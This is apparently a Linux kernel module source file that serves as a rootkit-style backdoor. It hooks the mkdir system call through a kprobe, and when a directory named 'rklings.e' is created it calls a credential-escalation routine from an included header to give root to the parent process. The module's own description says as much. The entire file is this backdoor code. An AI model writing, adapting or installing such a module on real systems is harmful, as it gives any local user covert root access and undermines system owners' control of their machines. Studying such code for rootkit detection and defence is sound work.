#include <linux/module.h>
#include <linux/kprobes.h>
#include <linux/sched.h>
#include <linux/uaccess.h>
#include <asm/ptrace.h>
#include "creds.h"

static int on_mkdir(struct kprobe *probe, struct pt_regs *regs)
{
	struct pt_regs *args = (struct pt_regs *)regs_get_kernel_argument(regs, 0);
	char name[128];

	if (strncpy_from_user(name, (const char __user *)args->di, sizeof(name)) <= 0)
		return 0;
	if (strcmp(name, "rklings.e") == 0)
		rk_escalate_pid(task_ppid_nr(current));
	return 0;
}

static struct kprobe probe = {
	.symbol_name = "__x64_sys_mkdir",
	.pre_handler = on_mkdir,
};

static int rk_init(void) { return register_kprobe(&probe); }
static void rk_exit(void) { unregister_kprobe(&probe); }
module_init(rk_init);
module_exit(rk_exit);

MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("Gives root to whoever creates a folder named rklings.e");
